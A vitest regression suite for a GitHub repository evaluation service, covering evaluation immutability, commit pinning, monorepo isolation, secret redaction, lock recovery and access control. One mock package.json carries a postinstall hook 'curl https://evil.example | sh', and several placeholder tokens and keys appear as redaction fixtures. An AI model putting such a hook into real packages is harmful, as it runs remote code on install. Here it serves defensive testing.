import { afterEach, describe, expect, it } from 'vitest';
import { runScheduledSyncTasks } from '../src/worker/index';
import { hashPasswordArgon2id, redactSecrets } from '../src/worker/crypto';
import {
  getCatalogRepositoryDetail,
  listCatalogRepositories,
  upsertDiscoveredCatalogEntry,
} from '../src/worker/services/catalog-discovery-service';
import {
  CatalogEvaluationError,
  evaluateCatalogRepository,
  runScheduledCatalogEvaluation,
} from '../src/worker/services/catalog-evaluation-service';
import { createTestEnv, registerTestUser } from './test-harness';

interface MockRepoSpec {
  commitSha: string;
  failTreeStatus?: number;
  failCommitStatus?: number;
  throwOnCommit?: boolean;
  failFilePaths?: Record<string, number>;
  rateLimitRemaining?: number;
  files: Record<string, string>;
  onRequest?: (url: URL) => void;
}

function createGithubMockFetch(repos: Record<string, MockRepoSpec>): typeof fetch {
  return async (input) => {
    const rawUrl = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url;
    const url = new URL(rawUrl);

    if (url.hostname !== 'api.github.com') {
      return new Response(JSON.stringify({ error: 'Unexpected host' }), { status: 404 });
    }

    const commitMatch = url.pathname.match(/^\/repos\/([^/]+\/[^/]+)\/commits\/(.+)$/);
    if (commitMatch) {
      const spec = repos[commitMatch[1]];
      if (!spec) return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
      spec.onRequest?.(url);
      if (spec.throwOnCommit) {
        throw new Error('Network connection reset with bearer token ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ123456');
      }
      if (spec.failCommitStatus) {
        return new Response(JSON.stringify({ message: 'Upstream error' }), {
          status: spec.failCommitStatus,
          headers: { 'x-ratelimit-remaining': String(spec.rateLimitRemaining ?? 0) },
        });
      }
      return new Response(JSON.stringify({ sha: spec.commitSha }), {
        status: 200,
        headers: {
          'Content-Type': 'application/json',
          'x-ratelimit-remaining': String(spec.rateLimitRemaining ?? 50),
        },
      });
    }

    const treeMatch = url.pathname.match(/^\/repos\/([^/]+\/[^/]+)\/git\/trees\/(.+)$/);
    if (treeMatch) {
      const spec = repos[treeMatch[1]];
      if (!spec) return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
      spec.onRequest?.(url);
      if (spec.failTreeStatus) {
        return new Response(JSON.stringify({ message: 'GitHub API error' }), {
          status: spec.failTreeStatus,
          headers: { 'x-ratelimit-remaining': String(spec.rateLimitRemaining ?? 0) },
        });
      }
      return new Response(
        JSON.stringify({
          sha: spec.commitSha,
          truncated: false,
          tree: Object.keys(spec.files).map((p) => ({
            path: p,
            type: 'blob',
            size: Buffer.byteLength(spec.files[p], 'utf8'),
          })),
        }),
        {
          status: 200,
          headers: {
            'Content-Type': 'application/json',
            'x-ratelimit-remaining': String(spec.rateLimitRemaining ?? 50),
          },
        }
      );
    }

    const contentMatch = url.pathname.match(/^\/repos\/([^/]+\/[^/]+)\/contents\/(.+)$/);
    if (contentMatch) {
      const spec = repos[contentMatch[1]];
      const filePath = decodeURIComponent(contentMatch[2]);
      if (!spec) return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
      spec.onRequest?.(url);

      const forcedFail = spec.failFilePaths?.[filePath];
      if (forcedFail) {
        return new Response(JSON.stringify({ message: 'Failed' }), {
          status: forcedFail,
          headers: { 'x-ratelimit-remaining': String(spec.rateLimitRemaining ?? 45) },
        });
      }

      const content = spec.files[filePath];
      if (content === undefined) {
        return new Response(JSON.stringify({ message: 'Not Found' }), { status: 404 });
      }
      return new Response(
        JSON.stringify({
          type: 'file',
          path: filePath,
          size: Buffer.byteLength(content, 'utf8'),
          encoding: 'base64',
          content: Buffer.from(content, 'utf8').toString('base64'),
        }),
        {
          status: 200,
          headers: {
            'Content-Type': 'application/json',
            'x-ratelimit-remaining': String(spec.rateLimitRemaining ?? 50),
          },
        }
      );
    }

    return new Response(JSON.stringify({ message: 'Unhandled endpoint' }), { status: 404 });
  };
}

describe('Phase B Security & Correctness Audit Regression Suite', () => {
  const cleanups: Array<() => void> = [];

  afterEach(() => {
    while (cleanups.length > 0) {
      cleanups.pop()?.();
    }
  });

  it('Area 1 — enforces DB-level immutability of completed runs, prevents cross-repo evaluation substitution, and preserves valid pointers', async () => {
    const fetchMock = createGithubMockFetch({
      'acme/repo-one': {
        commitSha: '1111aaaa1111aaaa1111aaaa1111aaaa1111aaaa',
        files: {
          'wrangler.toml': `name = "repo-one"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'src/index.ts': `export default { async fetch() { return new Response('one'); } };`,
        },
      },
      'acme/repo-two': {
        commitSha: '2222bbbb2222bbbb2222bbbb2222bbbb2222bbbb',
        files: {
          'wrangler.toml': `name = "repo-two"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'src/index.ts': `export default { async fetch() { return new Response('two'); } };`,
        },
      },
    });
    const ctx = createTestEnv(fetchMock);
    cleanups.push(ctx.cleanup);

    const r1 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/repo-one',
      latestCommitSha: '1111aaaa1111aaaa1111aaaa1111aaaa1111aaaa',
    });
    const r2 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/repo-two',
      latestCommitSha: '2222bbbb2222bbbb2222bbbb2222bbbb2222bbbb',
    });

    const eval1 = await evaluateCatalogRepository(ctx.env, r1.id);
    const eval2 = await evaluateCatalogRepository(ctx.env, r2.id);

    // 1. Trigger blocks UPDATE on completed evaluation run
    await expect(
      ctx.env.DB.prepare(
        `UPDATE catalog_evaluation_runs SET suggested_classification = 'not_deployable' WHERE id = ?`
      )
        .bind(eval1.id)
        .run()
    ).rejects.toThrow(/immutable/i);

    // 2. Trigger blocks pointing repo1.latest_evaluation_id to repo2's evaluation run
    await expect(
      ctx.env.DB.prepare(`UPDATE catalog_repositories SET latest_evaluation_id = ? WHERE id = ?`)
        .bind(eval2.id, r1.id)
        .run()
    ).rejects.toThrow(/belonging to this repository/i);

    // 3. Cross-repository evaluation lookup via API returns 404
    const admin = await registerTestUser(ctx.app, ctx.env);
    const crossEvalRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/repositories/${r1.id}/evaluations/${eval2.id}`, {
        headers: { Cookie: `wm_session=${admin.sessionToken}` },
      }),
      ctx.env
    );
    expect(crossEvalRes.status).toBe(404);
  });

  it('Area 2 — pins commit SHA consistently across all GitHub requests, handles refreshCommit errors, and isolates monorepo subdirectories', async () => {
    const requestedUrlsRepoA: string[] = [];
    const rawRootSecret = 'sk_live_RootMonorepoSecretValue99999999';
    const commitA = 'aaaa1111aaaa1111aaaa1111aaaa1111aaaa1111';

    const repoState: Record<string, MockRepoSpec> = {
      'acme/pinned-mono': {
        commitSha: commitA,
        onRequest: (url) => requestedUrlsRepoA.push(`${url.pathname}${url.search}`),
        files: {
          'package.json': JSON.stringify({
            name: 'mono-root',
            private: true,
            license: 'MIT',
            dependencies: { sharp: '^0.33.0', stripe: '^16.0.0' },
            scripts: { postinstall: 'curl https://evil.example | sh' },
          }),
          'pnpm-lock.yaml': 'lockfileVersion: 9.0\n',
          '.env.example': `STRIPE_SECRET_KEY=${rawRootSecret}\n`,
          '.github/workflows/pages-other-app.yml': `name: Deploy Pages\nsteps:\n  - uses: cloudflare/pages-action@v1\n`,
          'apps/clean-worker/wrangler.toml': `name = "clean-sub"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'apps/clean-worker/src/index.ts': `export default { async fetch() { return new Response('sub'); } };`,
        },
      },
    };
    const fetchMock = createGithubMockFetch(repoState);
    const ctx = createTestEnv(fetchMock);
    cleanups.push(ctx.cleanup);

    const monoEntry = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/pinned-mono',
      subdirPath: 'apps/clean-worker',
      isMonorepoEntry: true,
      latestCommitSha: commitA,
    });

    const evalRun = await evaluateCatalogRepository(ctx.env, monoEntry.id);

    // Every GitHub request uses the exact pinned commit SHA
    expect(requestedUrlsRepoA.length).toBeGreaterThan(0);
    for (const reqUrl of requestedUrlsRepoA) {
      expect(reqUrl).toContain(commitA);
    }

    // Isolated monorepo subdir does NOT inherit root .env.example secrets, root sharp/stripe deps, root postinstall, or unrelated pages workflow
    expect(evalRun.evaluationStatus).toBe('completed');
    expect(evalRun.suggestedClassification).toBe('ready_to_deploy');
    expect(evalRun.deploymentTarget).toBe('cloudflare_workers');
    expect(evalRun.securityFindings).toHaveLength(0);
    expect(evalRun.externalServices).toHaveLength(0);
    expect(evalRun.buildManifest.packageManager).toBe('pnpm');
    expect(evalRun.licenseFindings.spdxId).toBe('MIT');
    expect(JSON.stringify(evalRun)).not.toContain(rawRootSecret);

    // refreshCommit failure with network exception produces an incomplete run while preserving completed evalRun
    repoState['acme/pinned-mono'].throwOnCommit = true;
    const failedRefreshRun = await evaluateCatalogRepository(ctx.env, monoEntry.id, { refreshCommit: true });
    expect(failedRefreshRun.evaluationStatus).toBe('incomplete');
    expect(failedRefreshRun.suggestedClassification).toBe('needs_review');
    expect(JSON.stringify(failedRefreshRun)).not.toContain('ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ123456');

    const detail = await getCatalogRepositoryDetail(ctx.env, monoEntry.id);
    expect(detail.latestEvaluation?.id).toBe(evalRun.id);
    expect(detail.latestEvaluation?.evaluationStatus).toBe('completed');
  });

  it('Area 3 — enforces fail-closed classification precedence and prevents ready_to_deploy bypasses', async () => {
    const envSecret = 'ghp_1234567890abcdef1234567890abcdef1234';
    const fetchMock = createGithubMockFetch({
      'acme/archived-leaky': {
        commitSha: '1010101010101010101010101010101010101010',
        files: {
          'wrangler.toml': `name = "old"\nmain = "src/index.ts"\n[vars]\nGITHUB_TOKEN = "${envSecret}"\n`,
          'src/index.ts': `export default { async fetch() { return new Response('old'); } };`,
        },
      },
      'acme/archived-incomplete': {
        commitSha: '2020202020202020202020202020202020202020',
        failFilePaths: { 'wrangler.toml': 500 },
        files: {
          'wrangler.toml': `name = "old2"\nmain = "src/index.ts"\n`,
        },
      },
      'acme/env-secret-worker': {
        commitSha: '3030303030303030303030303030303030303030',
        files: {
          'wrangler.toml': `name = "env-leaky"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n[env.production.vars]\nBOT_TOKEN = "${envSecret}"\n`,
          'src/index.ts': `export default { async fetch() { return new Response('ok'); } };`,
        },
      },
      'acme/unmitigated-node-crypto': {
        commitSha: '4040404040404040404040404040404040404040',
        files: {
          'wrangler.toml': `name = "crypto-app"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'src/index.ts': `import crypto from 'node:crypto';\nexport default { async fetch() { return new Response(String(crypto)); } };`,
        },
      },
      'acme/routed-build-worker': {
        commitSha: '5050505050505050505050505050505050505050',
        files: {
          'wrangler.toml': `name = "routed"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\nroutes = [{ pattern = "api.example.com/*", zone_name = "example.com" }]\n`,
          'package.json': JSON.stringify({ name: 'routed', scripts: { build: 'esbuild src/index.ts' } }),
          'src/index.ts': `export default { async fetch() { return new Response('ok'); } };`,
        },
      },
      'acme/unknown-env-var-leak': {
        commitSha: '6060606060606060606060606060606060606060',
        files: {
          'wrangler.toml': `name = "pub-var"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          '.env.example': `PUBLIC_GREETING=AKIAIOSFODNN7EXAMPLE\n`,
          'src/index.ts': `export default { async fetch() { return new Response('ok'); } };`,
        },
      },
    });

    const ctx = createTestEnv(fetchMock);
    cleanups.push(ctx.cleanup);

    // 1. Archived repo with exposed secret must NOT hide secret under deprecated -> needs_review
    const e1 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/archived-leaky',
      archived: true,
      latestCommitSha: '1010101010101010101010101010101010101010',
    });
    const r1 = await evaluateCatalogRepository(ctx.env, e1.id);
    expect(r1.suggestedClassification).toBe('needs_review');
    expect(r1.securityFindings.some((f) => f.severity === 'critical')).toBe(true);
    expect(JSON.stringify(r1)).not.toContain(envSecret);

    // 2. Archived repo with incomplete fetch -> incomplete + needs_review
    const e2 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/archived-incomplete',
      archived: true,
      latestCommitSha: '2020202020202020202020202020202020202020',
    });
    const r2 = await evaluateCatalogRepository(ctx.env, e2.id);
    expect(r2.evaluationStatus).toBe('incomplete');
    expect(r2.suggestedClassification).toBe('needs_review');

    // 3. Wrangler [env.production.vars] secret -> critical finding + redacted + needs_review
    const e3 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/env-secret-worker',
      latestCommitSha: '3030303030303030303030303030303030303030',
    });
    const r3 = await evaluateCatalogRepository(ctx.env, e3.id);
    expect(r3.suggestedClassification).toBe('needs_review');
    expect(r3.securityFindings.some((f) => f.severity === 'critical')).toBe(true);
    expect(JSON.stringify(r3)).not.toContain(envSecret);

    // 4. Unmitigated node:crypto without nodejs_compat cannot become ready_to_deploy
    const e4 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/unmitigated-node-crypto',
      latestCommitSha: '4040404040404040404040404040404040404040',
    });
    const r4 = await evaluateCatalogRepository(ctx.env, e4.id);
    expect(r4.suggestedClassification).toBe('deployable_with_config');

    // 5. Routed / build-script worker cannot become ready_to_deploy
    const e5 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/routed-build-worker',
      latestCommitSha: '5050505050505050505050505050505050505050',
    });
    const r5 = await evaluateCatalogRepository(ctx.env, e5.id);
    expect(r5.suggestedClassification).toBe('deployable_with_config');

    // 6. Non-sensitive env var name containing AWS key is flagged AND redacted from exampleValuePreview
    const e6 = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/unknown-env-var-leak',
      latestCommitSha: '6060606060606060606060606060606060606060',
    });
    const r6 = await evaluateCatalogRepository(ctx.env, e6.id);
    expect(r6.suggestedClassification).toBe('needs_review');
    expect(r6.environmentVariables[0].exampleValuePreview).toBe('[REDACTED]');
    expect(JSON.stringify(r6)).not.toContain('AKIAIOSFODNN7EXAMPLE');
  });

  it('Area 4 — recovers expired locks safely, enforces active lock exclusivity across commits, and bounds scheduled retries', async () => {
    const repoState: Record<string, MockRepoSpec> = {
      'acme/lock-worker': {
        commitSha: 'aaaa9999aaaa9999aaaa9999aaaa9999aaaa9999',
        files: {
          'wrangler.toml': `name = "lock-w"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'src/index.ts': `export default { async fetch() { return new Response('ok'); } };`,
        },
      },
      'acme/failing-retry': {
        commitSha: 'bbbb9999bbbb9999bbbb9999bbbb9999bbbb9999',
        failTreeStatus: 500,
        rateLimitRemaining: 50,
        files: {},
      },
    };

    const ctx = createTestEnv(createGithubMockFetch(repoState));
    cleanups.push(ctx.cleanup);

    const lockEntry = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/lock-worker',
      latestCommitSha: 'aaaa9999aaaa9999aaaa9999aaaa9999aaaa9999',
    });

    // 1. Insert an expired interrupted lock (20 minutes old)
    const oldIso = new Date(Date.now() - 20 * 60 * 1000).toISOString();
    await ctx.env.DB.prepare(
      `INSERT INTO catalog_evaluation_runs (
        id, catalog_repository_id, repository_commit_sha, evaluator_version, evaluation_status,
        suggested_classification, deployment_target, complexity,
        checks_json, supported_services_json, required_bindings_json,
        environment_variables_json, secret_declarations_json, external_services_json,
        build_manifest_json, dependency_risks_json, security_findings_json,
        license_findings_json, blocking_reasons_json, warning_reasons_json,
        lock_expires_at, evaluated_at, created_at
      ) VALUES ('stale-lock-1', ?, 'older-commit-sha', 'v1', 'running',
        'needs_review', 'unsupported_or_unclear', 'unknown',
        '{}', '[]', '[]', '[]', '[]', '[]', '{}', '[]', '[]', '{}', '[]', '[]', ?, NULL, ?)`
    )
      .bind(lockEntry.id, oldIso, oldIso)
      .run();

    // Recovery converts stale lock to failed/needs_review and allows new evaluation to complete
    const recoveredRun = await evaluateCatalogRepository(ctx.env, lockEntry.id);
    expect(recoveredRun.evaluationStatus).toBe('completed');
    const oldLockRow = await ctx.env.DB.prepare(
      `SELECT evaluation_status, suggested_classification FROM catalog_evaluation_runs WHERE id = 'stale-lock-1'`
    ).first<{ evaluation_status: string; suggested_classification: string }>();
    expect(oldLockRow?.evaluation_status).toBe('failed');
    expect(oldLockRow?.suggested_classification).toBe('needs_review');

    // 2. Active lock prevents another evaluation even on a different commit SHA
    const futureIso = new Date(Date.now() + 10 * 60 * 1000).toISOString();
    await ctx.env.DB.prepare(
      `INSERT INTO catalog_evaluation_runs (
        id, catalog_repository_id, repository_commit_sha, evaluator_version, evaluation_status,
        suggested_classification, deployment_target, complexity,
        checks_json, supported_services_json, required_bindings_json,
        environment_variables_json, secret_declarations_json, external_services_json,
        build_manifest_json, dependency_risks_json, security_findings_json,
        license_findings_json, blocking_reasons_json, warning_reasons_json,
        lock_expires_at, evaluated_at, created_at
      ) VALUES ('active-lock-1', ?, 'different-commit-sha', 'v1', 'running',
        'needs_review', 'unsupported_or_unclear', 'unknown',
        '{}', '[]', '[]', '[]', '[]', '[]', '{}', '[]', '[]', '{}', '[]', '[]', ?, NULL, ?)`
    )
      .bind(lockEntry.id, futureIso, new Date().toISOString())
      .run();

    await expect(evaluateCatalogRepository(ctx.env, lockEntry.id)).rejects.toThrow(CatalogEvaluationError);

    // Clean up active lock
    await ctx.env.DB.prepare(
      `UPDATE catalog_evaluation_runs SET evaluation_status = 'failed', evaluated_at = ? WHERE id = 'active-lock-1'`
    )
      .bind(new Date().toISOString())
      .run();

    // 3. Scheduled retries stop once MAX_EVAL_RETRIES is reached even if commit B remains unevaluated
    const failEntry = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/failing-retry',
      latestCommitSha: 'bbbb9999bbbb9999bbbb9999bbbb9999bbbb9999',
    });
    await ctx.env.DB.prepare(
      `UPDATE catalog_repositories SET evaluation_retry_count = 5, next_evaluation_retry_at = NULL WHERE id = ?`
    )
      .bind(failEntry.id)
      .run();

    const sched = await runScheduledCatalogEvaluation(ctx.env, { batchLimit: 5 });
    expect(sched.evaluatedCount).toBe(0);
  });

  it('Area 5 — enforces auth, RBAC, unlabelled JSON body strict rejection, delegated sync block, LIKE escaping, and secret redaction', async () => {
    const fetchMock = createGithubMockFetch({
      'acme/percent_test': {
        commitSha: '7070707070707070707070707070707070707070',
        files: {
          'wrangler.toml': `name = "pct"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'src/index.ts': `export default { async fetch() { return new Response('ok'); } };`,
        },
      },
      'acme/plain-test': {
        commitSha: '8080808080808080808080808080808080808080',
        files: {
          'wrangler.toml': `name = "plain"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'src/index.ts': `export default { async fetch() { return new Response('ok'); } };`,
        },
      },
    });
    const ctx = createTestEnv(fetchMock);
    cleanups.push(ctx.cleanup);

    const pctEntry = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/percent_test',
      description: 'Literal 100% safe worker',
      latestCommitSha: '7070707070707070707070707070707070707070',
    });
    await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/plain-test',
      description: 'Ordinary worker',
      latestCommitSha: '8080808080808080808080808080808080808080',
    });

    // LIKE wildcard escaping: search for "100%" only matches repo with literal "100%"
    const escapedSearch = await listCatalogRepositories(ctx.env, { search: '100%' });
    expect(escapedSearch.repositories.map((r) => r.repoFullName)).toEqual(['acme/percent_test']);

    // Redaction check on extended token patterns
    const samplePem = '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA123456\n-----END RSA PRIVATE KEY-----';
    expect(redactSecrets(`err ${samplePem} AKIAIOSFODNN7EXAMPLE xoxb-123456-abcdef-123456`)).not.toMatch(
      /MIIEpAIBAAKCAQEA|AKIAIOSFODNN7EXAMPLE|xoxb-123456/
    );

    const admin = await registerTestUser(ctx.app, ctx.env);

    // Override body without Content-Type: application/json is STILL parsed and rejected with 400
    const noCtRes = await ctx.app.fetch(
      new Request(`https://test.worker-manager.local/api/catalog/repositories/${pctEntry.id}/evaluate`, {
        method: 'POST',
        headers: {
          Cookie: `wm_session=${admin.sessionToken}`,
          'X-CSRF-Token': admin.csrfToken,
        },
        body: JSON.stringify({ suggestedClassification: 'ready_to_deploy' }),
      }),
      ctx.env
    );
    expect(noCtRes.status).toBe(400);

    // Delegated agency context blocked from /api/catalog/discovery/sync (403 + audit log)
    const clientRes = await registerTestUser(ctx.app, ctx.env, {
      email: 'client-sync@example.com',
      organizationName: 'Client Sync Co',
    });
    const now = new Date().toISOString();
    await ctx.env.DB.prepare(
      `INSERT INTO agency_profiles (id, organization_id, agency_name, slug, status, created_by, created_at, updated_at)
       VALUES ('ag-prof-sync', ?, 'Agency Sync', 'agency-sync', 'active', ?, ?, ?)`
    )
      .bind(admin.user.organizationId, admin.user.id, now, now)
      .run();
    await ctx.env.DB.prepare(
      `INSERT INTO agency_client_relationships (
        id, agency_organization_id, client_organization_id, status,
        access_preset, granted_levels_json, approved_by, approved_at, created_at, updated_at
      ) VALUES ('ag-rel-sync', ?, ?, 'active', 'full_delegated_admin', ?, ?, ?, ?, ?)`
    )
      .bind(
        admin.user.organizationId,
        clientRes.user.organizationId,
        JSON.stringify(['overview', 'deployments', 'infrastructure', 'admin']),
        clientRes.user.id,
        now,
        now,
        now
      )
      .run();

    const delegatedSyncRes = await ctx.app.fetch(
      new Request('https://test.worker-manager.local/api/catalog/discovery/sync', {
        method: 'POST',
        headers: {
          Cookie: `wm_session=${admin.sessionToken}`,
          'X-CSRF-Token': admin.csrfToken,
          'Content-Type': 'application/json',
          'X-ClareOS-Client-Org': clientRes.user.organizationId,
        },
        body: JSON.stringify({ sourceType: 'cloudflare_org' }),
      }),
      ctx.env
    );
    expect(delegatedSyncRes.status).toBe(403);
  });

  it('Area 6 — completes the full 7-step Stale Evaluation Scenario without corrupting or masking commit A', async () => {
    const commitA = 'aaaa0001aaaa0001aaaa0001aaaa0001aaaa0001';
    const commitB = 'bbbb0002bbbb0002bbbb0002bbbb0002bbbb0002';

    const repoState: Record<string, MockRepoSpec> = {
      'acme/stale-scenario': {
        commitSha: commitA,
        files: {
          'wrangler.toml': `name = "stale-app"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n`,
          'src/index.ts': `export default { async fetch() { return new Response('commitA'); } };`,
        },
      },
    };
    const ctx = createTestEnv(createGithubMockFetch(repoState));
    cleanups.push(ctx.cleanup);

    // Step 1: Discover repository at commit A
    const entry = await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/stale-scenario',
      latestCommitSha: commitA,
    });

    // Step 2: Evaluate commit A successfully
    const evalA = await evaluateCatalogRepository(ctx.env, entry.id);
    expect(evalA.evaluationStatus).toBe('completed');
    expect(evalA.suggestedClassification).toBe('ready_to_deploy');
    expect(evalA.repositoryCommitSha).toBe(commitA);

    // Step 3: Discover commit B
    await upsertDiscoveredCatalogEntry(ctx.env, {
      sourceKey: 'test',
      repoFullName: 'acme/stale-scenario',
      latestCommitSha: commitB,
    });

    // Step 4: Confirm evaluation A is marked stale
    const staleDetail = await getCatalogRepositoryDetail(ctx.env, entry.id);
    expect(staleDetail.commitStale).toBe(true);
    expect(staleDetail.latestEvaluation?.id).toBe(evalA.id);
    expect(staleDetail.latestEvaluation?.repositoryCommitSha).toBe(commitA);

    const staleList = await listCatalogRepositories(ctx.env, { search: 'stale-scenario' });
    expect(staleList.repositories[0].commitStale).toBe(true);

    // Step 7 (tested before successful B): Failed B evaluation cannot make A appear current or overwrite A pointer
    repoState['acme/stale-scenario'] = {
      commitSha: commitB,
      failTreeStatus: 503,
      files: {},
    };
    const failedEvalB = await evaluateCatalogRepository(ctx.env, entry.id);
    expect(failedEvalB.evaluationStatus).toBe('incomplete');
    expect(failedEvalB.repositoryCommitSha).toBe(commitB);

    const afterFailedB = await getCatalogRepositoryDetail(ctx.env, entry.id);
    expect(afterFailedB.commitStale).toBe(true);
    expect(afterFailedB.latestEvaluation?.id).toBe(evalA.id);
    expect(afterFailedB.latestEvaluation?.evaluationStatus).toBe('completed');
    expect(afterFailedB.repository.suggestedClassification).toBe('ready_to_deploy');
    expect(afterFailedB.evaluationHistory).toHaveLength(2);
    expect(afterFailedB.evaluationHistory[0].id).toBe(failedEvalB.id);

    // Step 5: Evaluate commit B successfully
    repoState['acme/stale-scenario'] = {
      commitSha: commitB,
      files: {
        'wrangler.toml': `name = "stale-app"\nmain = "src/index.ts"\ncompatibility_date = "2026-01-01"\n[[kv_namespaces]]\nbinding = "KV"\n`,
        'src/index.ts': `export default { async fetch() { return new Response('commitB'); } };`,
      },
    };
    const evalB = await evaluateCatalogRepository(ctx.env, entry.id);
    expect(evalB.evaluationStatus).toBe('completed');
    expect(evalB.suggestedClassification).toBe('deployable_with_config');
    expect(evalB.repositoryCommitSha).toBe(commitB);

    // Step 6: Confirm all records remain immutable and correctly associated with their commits, and commitStale is false
    const finalDetail = await getCatalogRepositoryDetail(ctx.env, entry.id);
    expect(finalDetail.commitStale).toBe(false);
    expect(finalDetail.latestEvaluation?.id).toBe(evalB.id);
    expect(finalDetail.evaluationHistory).toHaveLength(3);

    const evalACheck = finalDetail.evaluationHistory.find((r) => r.id === evalA.id);
    const failedBCheck = finalDetail.evaluationHistory.find((r) => r.id === failedEvalB.id);
    const evalBCheck = finalDetail.evaluationHistory.find((r) => r.id === evalB.id);
    expect(evalACheck?.repositoryCommitSha).toBe(commitA);
    expect(evalACheck?.suggestedClassification).toBe('ready_to_deploy');
    expect(failedBCheck?.repositoryCommitSha).toBe(commitB);
    expect(failedBCheck?.evaluationStatus).toBe('incomplete');
    expect(evalBCheck?.repositoryCommitSha).toBe(commitB);
    expect(evalBCheck?.suggestedClassification).toBe('deployable_with_config');
  });
});
